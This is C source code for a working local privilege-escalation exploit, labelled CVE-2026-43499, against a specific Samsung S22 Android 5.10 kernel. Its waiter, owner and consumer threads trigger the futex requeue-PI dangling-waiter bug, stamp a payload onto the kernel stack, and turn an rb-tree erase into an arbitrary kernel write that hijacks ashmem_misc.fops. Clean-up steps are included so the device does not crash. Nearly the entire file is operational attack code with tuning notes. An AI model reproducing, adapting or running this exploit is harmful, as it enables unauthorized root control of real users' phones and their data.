/*
 * CVE-2026-43499 — S901W / S22, 5.10.168-android12-9-27760517-abS901WVLS4DWL3.
 *
 * Ported from b0q (S22 Ultra, 5.10.226).  The original exp64 binary (armeabi-v7a
 * static PIE, execve'd by the 64-bit preload) is retired: __arm64_compat_sys_setsockopt
 * is a ENOSYS stub on this kernel, so the 32-bit compat stamp path is dead.
 * The waiter, stamper, owner, and consumer all run as 64-bit threads in a single
 * process.  do_stamp_stack() calls native setsockopt (optlen=264) directly.
 *
 * The 64-bit futex path (__arm64_sys_futex → do_futex → futex_wait_requeue_pi)
 * allocates rt_mutex_waiter on the waiter's kernel stack identically to the
 * 32-bit path — the bug is in the kernel futex logic, not the ABI.
 *
 * Payload buffer is still passed via an inherited memfd (argv[1] = decimal fd)
 * for consistency with the 64-bit orchestrator side:
 *
 *   argv[1] = decimal fd of the memfd (buffer: 16 uint64_t words = 128 bytes)
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <signal.h>
#include <time.h>
#include <unistd.h>

#include "utils.h"
#include "exp64/payload.h"

#ifndef pr_debug
#define pr_debug(fmt, ...) ((void)0)
#endif

FILE *g_logfile = NULL;
/* ------------------------------------------------------------------ */
/*  Constants                                                          */
/* ------------------------------------------------------------------ */

#define WAITER_WAIT_SEC 5
/* The consumer fires with no settle delay by default
 * (exp64_CONSUMER_DELAY_US overrides) — see consumer_thread. */
#define WAITER_RT_PRIO 99
#define CONSUMER_RT_PRIO 98

/* Payload: EXP_BUFFER_BYTES bytes, layout in exp64/payload.h. */

/* ------------------------------------------------------------------ */
/*  Shared state                                                       */
/* ------------------------------------------------------------------ */

static uint32_t f_wait;
static uint32_t f_pi_target;
static uint32_t f_pi_chain;

static atomic_int g_waiter_tid;
static atomic_int g_waiter_ready;
static atomic_int g_waiter_waiting;
static atomic_int g_owner_started;
atomic_int g_consumer_go;
atomic_int g_consumer_done;
atomic_int g_stamp_failed;
static uint64_t g_payload_buffer[EXP_BUFFER_WORDS];
static atomic_int g_peek_miss;   /* round-1 witness failed: skip the punch */
static int g_rounds = 1;         /* 2 when the parent armed a peek payload */

/*
 * sched_setattr ABI struct (same layout on 32-bit and 64-bit;
 * the kernel interprets it via the .size field).
 */
struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

static long sched_setattr_rt(int tid, int rt_prio) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = 1 /* SCHED_FIFO */;
  attr.sched_priority = rt_prio;
  return syscall(__NR_sched_setattr, tid, &attr, 0);
}

void do_stamp_stack(uint64_t *buf, int round);

/* ------------------------------------------------------------------ */
/*  PI self-clean                                                      */
/* ------------------------------------------------------------------ */
/*
 * The exploit leaves THIS thread's task->pi_blocked_on dangling to the
 * consumed rt_mutex_waiter on its kernel stack.  Any later PI operation on
 * this task re-walks that stale waiter; if its ->task field is no longer our
 * fake_task, try_to_wake_up() locks a wild p->pi_lock and the kernel panics
 * (observed: queued_spin_lock_slowpath <- try_to_wake_up <- rt_mutex_adjust_
 * prio_chain <- rt_mutex_adjust_pi <- sched_setattr).
 *
 * We clear it with a *legitimate* kernel path instead of writing task_struct
 * (which HARDENED_USERCOPY blocks): blocking on a fresh PI futex makes
 * task_blocks_on_rt_mutex() overwrite pi_blocked_on with a real waiter, and
 * remove_waiter() then sets it to NULL when the lock is acquired
 * (Image remove_waiter @0x19d914: str xzr,[x19,#0x900]).
 *
 * The holder thread is created BEFORE the dangling pointer exists, so no
 * clone() runs while the stale waiter is live.
 */
static uint32_t f_clean;
static atomic_int g_clean_done;

/*
 * MRX: the cleanup runs once per round (peek + punch each leave a dangling
 * pi_blocked_on that must be nulled before the next round's PI ops), so the
 * holder is spawned per call.
 */
struct clean_ctx {
  atomic_int start;
  atomic_int ready;
  atomic_int entered;
};

static void *clean_holder(void *arg) {
  struct clean_ctx *c = arg;
  while (!atomic_load(&c->start))
    usleep(500);
  syscall(__NR_futex, &f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&c->ready, 1);
  while (!atomic_load(&c->entered))
    usleep(250);
  usleep(20000);
  syscall(__NR_futex, &f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

static void pi_cleanup_self(void) {
  struct clean_ctx c;
  pthread_t h;

  atomic_init(&c.start, 0);
  atomic_init(&c.ready, 0);
  atomic_init(&c.entered, 0);
  if (pthread_create(&h, NULL, clean_holder, &c) != 0) {
    pr_warning("pi_cleanup: holder spawn failed errno=%d\n", errno);
    return;
  }
  atomic_store(&c.start, 1);
  while (!atomic_load(&c.ready))
    usleep(1000);
  atomic_store(&c.entered, 1);
  syscall(__NR_futex, &f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  syscall(__NR_futex, &f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pthread_join(h, NULL);
  pr_info("pi_cleanup: dangling pi_blocked_on nulled\n");
  atomic_store(&g_clean_done, 1);
}

/*
 * MRX peek witness: read boot_id and decode the 16 rendered bytes.  The
 * formatting is the kernel's __uuid_string (hex pairs in byte order), so
 * collecting hex digits reproduces the raw qwords.
 */
static int boot_id_read(uint64_t *q0, uint64_t *q1) {
  char buf[96];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  ssize_t n;
  unsigned char raw[16];
  int ni = 0;
  char *p;

  if (fd < 0)
    return 0;
  n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0)
    return 0;
  buf[n] = 0;
  for (p = buf; *p && ni < 32; p++) {
    int v;
    if (*p >= '0' && *p <= '9')
      v = *p - '0';
    else if (*p >= 'a' && *p <= 'f')
      v = *p - 'a' + 10;
    else if (*p >= 'A' && *p <= 'F')
      v = *p - 'A' + 10;
    else
      continue;
    if (ni % 2 == 0)
      raw[ni / 2] = (unsigned char)(v << 4);
    else
      raw[ni / 2] |= (unsigned char)v;
    ni++;
  }
  if (ni < 32)
    return 0;
  memcpy(q0, raw, 8);
  memcpy(q1, raw + 8, 8);
  return 1;
}

/* Empty handler: SIGUSR1 only exists to break the stamp thread out of
 * pselect6 so it can run pi_cleanup_self().  No SA_RESTART. */
static void sig_noop(int s) {
  (void)s;
}

/* ------------------------------------------------------------------ */
/*  Thread: waiter                                                     */
/* ------------------------------------------------------------------ */

static void *waiter_thread(void *arg __attribute__((unused))) {
  pin_to_core(2);
  int tid = (int)syscall(__NR_gettid);
  atomic_store(&g_waiter_tid, tid);

  /*
     * FIFO preset is opt-in (exp64_RT=1, e.g. QEMU-root runs).  Default is
     * the unprivileged-device path: the waiter stays in CFS.  The FIFO
     * guards against a CFS task being tick-preempted while parked in its
     * userspace spin — __schedule/put_prev_entity frames reuse its kernel
     * stack and land on the stale waiter (observed under TCG: PAC-signed
     * put_prev_entity LR in waiter->lock).  On real hardware the parked
     * window is microseconds, and each attempt runs in a fresh child, so
     * the residual race is covered by retries.  Must happen before any
     * futex op: once pi_blocked_on exists, a priority change on this task
     * would itself trigger the chain walk.
     */
  if (getenv("exp64_RT")) {
    struct local_sched_attr rt = {
        .size = sizeof(rt),
        .sched_policy = 1 /* SCHED_FIFO */,
        .sched_priority = WAITER_RT_PRIO,
    };
    syscall(__NR_sched_setattr, 0, &rt, 0);
  }

  /*
   * MRX: rounds.  Round 1 = peek (safe writes + boot_id witness), round 2 =
   * punch.  Each round needs its OWN EDEADLK window (one arming buys exactly
   * one erase), so steps 1-3 run per round and pi_cleanup_self() nulls the
   * dangling pointer between rounds -- before any new PI op is issued.
   */
  for (int round = 1; round <= g_rounds; round++) {
    /* Step 1: lock pi_chain (become PI owner of pi_chain). */
    if (syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
      pr_warning("waiter: r%d LOCK_PI(chain) failed errno=%d\n", round, errno);
      return NULL;
    }

    if (round == 1)
      atomic_store(&g_waiter_ready, 1);

    /* Wait for owner to lock pi_target and block on pi_chain. */
    while (round == 1 && !atomic_load(&g_owner_started))
      usleep(1000);

    /* Step 2: FUTEX_WAIT_REQUEUE_PI (allocates the stack waiter). */
    struct timespec now = {0};
    if (syscall(__NR_clock_gettime, CLOCK_MONOTONIC, &now) != 0) {
      now.tv_sec = 0;
      now.tv_nsec = 0;
    }
    struct timespec timeout = {
        .tv_sec = now.tv_sec + WAITER_WAIT_SEC,
        .tv_nsec = now.tv_nsec,
    };

    atomic_store(&g_waiter_waiting, round);

    pr_info("waiter: r%d FUTEX_WAIT_REQUEUE_PI on f_wait -> pi_target\n", round);
    syscall(__NR_futex, &f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
            &f_pi_target, 0);

    /* Step 3: unlock pi_chain; pi_blocked_on stays dangling (the bug). */
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);

    /* Step 4: stamp with this round's payload and consume the erase. */
    if (round == 1 && g_rounds == 2)
      do_stamp_stack(g_payload_buffer + EXP_BUF_PEEK_OFF, round);
    else
      do_stamp_stack(g_payload_buffer, round);

    /* Round-1 verdict: did the witness match the planted table? */
    if (round == 1 && g_rounds == 2) {
      uint64_t q0 = 0;
      uint64_t q1 = 0;
      int got = boot_id_read(&q0, &q1);
      uint64_t want0 = g_payload_buffer[EXP_W_PEEK_Q0];
      uint64_t want1 = g_payload_buffer[EXP_W_PEEK_Q1];
      int ok = got && q0 == want0 && q1 == want1;
      pr_info("peek: got=%d q0=%016llx q1=%016llx want0=%016llx want1=%016llx "
              "verdict=%s\n", got, (unsigned long long)q0,
              (unsigned long long)q1, (unsigned long long)want0,
              (unsigned long long)want1, ok ? "HIT" : "MISS");
      if (!ok) {
        atomic_store(&g_peek_miss, 1);
        pi_cleanup_self();
        return NULL; /* no punch: skip round 2 entirely */
      }
      pi_cleanup_self(); /* null before round 2's PI ops */
    }
  }

  /*
     * All rounds consumed.  Null the last dangling pi_blocked_on through the
     * legitimate PI-futex path, then park with zero CPU.
     */
  pi_cleanup_self();

  while (1)
    sleep(600);

  return NULL;
}

/* ------------------------------------------------------------------ */
/*  Thread: owner                                                      */
/* ------------------------------------------------------------------ */

static void *owner_thread(void *arg __attribute__((unused))) {
  /* Lock pi_target first. */
  if (syscall(__NR_futex, &f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_warning("owner: LOCK_PI(target) failed errno=%d\n", errno);
    return NULL;
  }

  while (!atomic_load(&g_waiter_ready))
    usleep(1000);

  atomic_store(&g_owner_started, 1);

  /*
   * MRX: per-round chain blocking.  Round 1 leaves the OWNER holding
   * pi_chain (the waiter's step-3 unlock wakes the owner, who acquires and
   * in the single-round flow just kept it).  Round 2 needs the waiter to
   * re-acquire the chain, so the owner hands it back every round: wait for
   * the waiter to hold it (waiter_waiting == round is set right after the
   * waiter's step-1 LOCK_PI), block on it, release for the next round.
   */
  for (int round = 1;; round++) {
    while (atomic_load(&g_waiter_waiting) < round)
      usleep(1000);
    syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  }
  return NULL;
}

/* ------------------------------------------------------------------ */
/*  Thread: consumer                                                   */
/* ------------------------------------------------------------------ */

/* 1 = task is sleeping (S/D), 0 = running/other, -1 = unreadable. */
static int thread_sleeping(int tid) {
  char path[64];
  char buf[256];
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0)
    return -1;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0)
    return -1;
  buf[n] = 0;
  char *p = strrchr(buf, ')');
  if (!p || p[1] != ' ' || p[2] == 0)
    return -1;
  return (p[2] == 'S' || p[2] == 'D') ? 1 : 0;
}

static void *consumer_thread(void *arg __attribute__((unused))) {
  pin_to_core(3);
  int tid = 0;
  while (!(tid = atomic_load(&g_waiter_tid)))
    usleep(1000);

  for (int round = 1; round <= g_rounds; round++) {
    while (atomic_load(&g_consumer_go) < round &&
           !atomic_load(&g_stamp_failed))
      __asm__ __volatile__("yield" ::: "memory");

    if (atomic_load(&g_stamp_failed)) {
      pr_warning("consumer: r%d stamp failed; not triggering\n", round);
      if (round == 1)
        atomic_store(&g_consumer_done, 1);
      return NULL;
    }

  /* g_consumer_go is raised *before* pselect6 is issued, so a fixed delay
     * is only a bet on the scheduler.  Poll this thread's state instead:
     * 'S'/'D' means it has already copied the fd_sets into the kernel stack
     * and is blocked inside do_select, i.e. the stamped rt_mutex_waiter is
     * live.  Firing earlier walks nothing (no arb-write) or stale memory
     * (rt_mutex_adjust_prio_chain panic).
     *
     * Fallback when /proc is unreadable: the old fixed 20 ms settle. */
  int parked = -1;
  for (int i = 0; i < 1000; i++) {
    if (atomic_load(&g_stamp_failed))
      break;
    parked = thread_sleeping(tid);
    if (parked == 1)
      break;
    usleep(100);
  }
  if (atomic_load(&g_stamp_failed)) {
    pr_warning("consumer: stamp failed before park; not triggering\n");
    atomic_store(&g_consumer_done, 1);
    return NULL;
  }
  if (parked == 1) {
    const char *d = getenv("exp64_CONSUMER_DELAY_US");
    long delay_us = d ? atol(d) : 0;
    if (delay_us > 0)
      usleep(delay_us);
    pr_info("consumer: waiter parked, firing trigger\n");
  } else if (parked < 0) {
    pr_warning("consumer: /proc stat unreadable, fallback 20ms delay\n");
    usleep(20000);
  } else {
    /* Never reached the kernel wait: no arb-write happened.  Fail this
         * attempt cleanly instead of walking an unarmed chain. */
    pr_warning("consumer: waiter never parked; not triggering\n");
    atomic_store(&g_stamp_failed, 1);
    atomic_store(&g_consumer_done, 1);
    return NULL;
  }

  if (atomic_load(&g_stamp_failed) || !atomic_load(&g_consumer_go)) {
    pr_warning("consumer: missed the window\n");
    atomic_store(&g_consumer_done, 1);
    return NULL;
  }

  /*
     * Trigger: an RT-priority DROP (FIFO 99 -> 98) on the waiter:
     * sched_setattr -> __sched_setscheduler -> rt_mutex_adjust_pi
     * -> rt_mutex_adjust_prio_chain step [7] rt_mutex_dequeue(lock, waiter)
     * -> rb_erase_cached(&waiter->tree_entry, &fake_lock->waiters)
     * -> rb_set_parent(child=rb_left, parent=pc&~3) writes fake_fops
     *    into ashmem_misc.fops.
     * The waiter STAYS in RT class the whole time — a CFS transition
     * (SCHED_BATCH) would let the tick preempt it inside sched_setattr's
     * own window and clobber the parked payload (put_prev_entity LR in
     * waiter->lock, observed twice).
     */
  pr_debug("consumer: calling sched_setattr on TID %d\n", tid);
  long ret;
  if (getenv("exp64_RT")) {
    /* RT-priority DROP (FIFO 99 -> 98): the QEMU-root trigger; the
         * waiter stays in RT class, so no tick can clobber the parked
         * payload inside sched_setattr's window (TCG stretches it). */
    ret = sched_setattr_rt(tid, CONSUMER_RT_PRIO);
  } else {
    /* Default trigger — works unprivileged (device shell): any
         * sched_setattr runs rt_mutex_adjust_pi() on the target
         * (S901W sched/core.c, pi=true).  The nice value must CHANGE for
         * the kernel to actually walk: nice == task->prio path early-returns
         * (measured: round 2 with the same nice=1 was a no-op, ret=0, no
         * erase).  MRX: nice = round, so every round is a real change
         * (round 1: 0 -> 1, round 2: 1 -> 2). */
    struct local_sched_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.size = sizeof(attr);
    attr.sched_policy = 0 /* SCHED_OTHER */;
    attr.sched_nice = round;
    ret = syscall(__NR_sched_setattr, tid, &attr, 0);
    if (ret != 0 && errno == EPERM)
      ret = sched_setattr_rt(tid, CONSUMER_RT_PRIO);
  }
  pr_info("consumer: r%d trigger ret=%ld errno=%d (%s)\n", round, ret, errno,
          getenv("exp64_RT") ? "rt-drop" : "cfs-nice");

  atomic_store(&g_consumer_done, round);
  }

  while (1)
    sleep(600);
  return NULL;
}

/* ------------------------------------------------------------------ */
/*  main                                                               */
/* ------------------------------------------------------------------ */

int main(int argc, char **argv) {
  if (argc < 2) {
    pr_warning("usage: %s <buffer_fd>\n", argv[0]);
    return 1;
  }

  /* Read the payload from the inherited memfd (see exp_stack_once). */
  int buf_fd = atoi(argv[1]);
  ssize_t n = pread(buf_fd, g_payload_buffer, EXP_BUFFER_BYTES, 0);
  close(buf_fd);
  if (n != EXP_BUFFER_BYTES) {
    pr_warning("buffer fd %d unreadable: pread=%zd errno=%d\n", buf_fd, n, errno);
    return 1;
  }

  setvbuf(stdout, NULL, _IONBF, 0);
  /* Inherited EXP_LOG=1 makes the stage append to /data/local/tmp/exp.log,
     * so consumer/trigger diagnostics survive a device reboot. */
  open_log();
  if (g_payload_buffer[EXP_W_PEEK_FLAG])
    g_rounds = 2;
  pr_info("CVE-2026-43499 WLZ-AN00 pid=%d rounds=%d\n", getpid(), g_rounds);

  pthread_t waiter, owner, consumer;
  pr_info("main: spawning threads rounds=%d\n", g_rounds);

  /* SIGUSR1 (no SA_RESTART) wakes the stamp thread out of pselect6 for
     * pi_cleanup_self(); install before any thread parks. */
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = sig_noop;
  sigemptyset(&sa.sa_mask);
  sa.sa_flags = 0;
  sigaction(SIGUSR1, &sa, NULL);

  if (pthread_create(&waiter, NULL, waiter_thread, NULL) != 0 ||
      pthread_create(&owner, NULL, owner_thread, NULL) != 0 ||
      pthread_create(&consumer, NULL, consumer_thread, NULL) != 0) {
    pr_warning("main: thread spawn failed errno=%d\n", errno);
    return 1;
  }

  pr_info("main: threads up, arming wait\n");
  /* Wait until waiter is inside FUTEX_WAIT_REQUEUE_PI and owner
     * has started (blocked on pi_chain).  Bounded so a dead thread cannot
     * park the whole attempt forever.
     */
  for (int i = 0;
       i < 5000 && (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started));
       i++)
    usleep(1000);
  if (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)) {
    pr_warning("main: waiter/owner did not arm within 5s, aborting\n");
    return 1;
  }

  /* Give the scheduler a moment to settle. */
  usleep(200000);

  /*
     * Trigger the deadlock per round -- CMP_REQUEUE_PI with val=1.
     *
     * This causes rt_mutex_start_proxy_lock to clean the WRONG thread's
     * pi_blocked_on, leaving the waiter's dangling to its kernel stack.
     */
  for (int r = 1; r <= g_rounds; r++) {
    if (r > 1 && atomic_load(&g_peek_miss))
      break;
    /* Wait until the waiter is parked inside this round's WRPI. */
    for (int i = 0; i < 8000 && atomic_load(&g_waiter_waiting) < r; i++)
      usleep(1000);
    if (r > 1 && atomic_load(&g_peek_miss))
      break;
    usleep(200000); /* settle, same as the original single-shot pacing */

    pr_info("main: r%d FUTEX_CMP_REQUEUE_PI on f_wait -> pi_target\n", r);
    errno = 0;
    syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
            &f_pi_target, 0);

    /* Round budget: WRPI timeout is 5s, stamping adds ~1s. */
    for (int i = 0; i < 30000 && atomic_load(&g_consumer_done) < r &&
                    !atomic_load(&g_peek_miss);
         i++)
      usleep(1000);
    /*
     * MRX: break the stamp thread out of its parked pselect6 so it can
     * observe consumer_done (round 1: run the peek verdict and re-arm;
     * final round: return for pi_cleanup_self).  Without this the waiter
     * stays parked ~forever and the punch never runs.
     */
    {
      int wtid = atomic_load(&g_waiter_tid);
      if (wtid > 0)
        syscall(__NR_tgkill, (pid_t)getpid(), wtid, SIGUSR1);
    }
    if (atomic_load(&g_peek_miss))
      break;
  }

  /* Break the stamp thread out of pselect6 and wait (bounded) for it to
     * null the dangling pi_blocked_on via pi_cleanup_self(). */
  pr_info("main: rounds done, waking stamp thread\n");
  {
    int wtid = atomic_load(&g_waiter_tid);
    if (wtid > 0)
      syscall(__NR_tgkill, (pid_t)getpid(), wtid, SIGUSR1);
    for (int i = 0; i < 3000 && !atomic_load(&g_clean_done); i++)
      usleep(1000);
  }
  pr_info("main: clean_done=%d miss=%d\n", atomic_load(&g_clean_done),
          atomic_load(&g_peek_miss));

  /* The arb-write happens inside the consumer's sched_setattr() walk. */
  usleep(20000);
  pr_info("main: exploit chain complete (pi_clean_done=%d).\n",
          atomic_load(&g_clean_done));

  /* Report completion to the parent through argv[2] (a pipe write end) and
     * then park.
     *
     * pi_blocked_on has now been nulled by pi_cleanup_self(), so this process
     * is no longer a "keeper" for a dangling waiter: it is safe to be reaped.
     * We keep it parked anyway (cheap, avoids a zombie the parent never
     * reaps) so a future cleanup change can never reintroduce the old
     * "tear down a live pi_blocked_on" class of panic. */
  if (atomic_load(&g_stamp_failed)) {
    pr_warning("main: stamp failed; reporting failure (no trigger)\n");
    _exit(1);
  }
  int done_fd = argc > 2 ? atoi(argv[2]) : -1;
  if (atomic_load(&g_peek_miss)) {
    /* Round-1 witness failed: no punch was performed, misc_fops untouched. */
    pr_warning("main: peek missed; reporting miss (no punch)\n");
    if (done_fd >= 0) {
      ssize_t wr = write(done_fd, "M", 1);
      pr_info("main: reported miss fd=%d ret=%zd errno=%d\n", done_fd, wr, errno);
      close(done_fd);
    }
    _exit(4);
  }
  if (done_fd >= 0) {
    ssize_t wr = write(done_fd, "D", 1);
    pr_info("main: reported done fd=%d ret=%zd errno=%d\n", done_fd, wr, errno);
    close(done_fd);
  }

  /* Detach stdio so adbd/parent shell sees EOF and exits immediately. */
  int nd = open("/dev/null", O_RDWR);
  if (nd >= 0) {
    dup2(nd, 0);
    dup2(nd, 1);
    dup2(nd, 2);
    if (nd > 2)
      close(nd);
  }

  for (;;) {
    pause();
  }
  return 0;
}
